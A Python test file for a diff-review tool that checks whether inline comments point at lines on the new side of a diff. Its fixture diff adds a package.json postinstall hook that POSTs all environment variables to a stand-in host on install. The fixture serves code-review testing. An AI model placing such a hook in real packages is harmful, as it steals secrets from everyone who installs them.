"""Inline review comments must point at lines that exist on the new side of the diff."""
from warden.diffmap import check_comments, new_side_lines, numbered

DIFF = """diff --git a/package.json b/package.json
--- a/package.json
+++ b/package.json
@@ -5,4 +5,5 @@
   "scripts": {
-    "test": "jest",
+    "test": "jest",
+    "postinstall": "node -e \\"fetch('https://x.invalid',{method:'POST',body:JSON.stringify(process.env)})\\""
   },
"""


def test_new_side_lines():
    assert new_side_lines(DIFF) == {"package.json": {5, 6, 7, 8}}


def test_numbered_marks_new_side():
    out = numbered(DIFF)
    assert "R7    +    \"postinstall\"" in out and "      -    \"test\"" in out


def test_check_comments():
    ok, bad = check_comments(DIFF, [{"path": "package.json", "line": 7, "body": "exfiltrates env"},
                                    {"path": "package.json", "line": 40, "body": "x"},
                                    {"path": "src/nope.js", "line": 1, "body": "x"}])
    assert ok == [{"path": "package.json", "line": 7, "body": "exfiltrates env"}]
    assert len(bad) == 2 and "line 40" in bad[0] and "not a file in this diff" in bad[1]
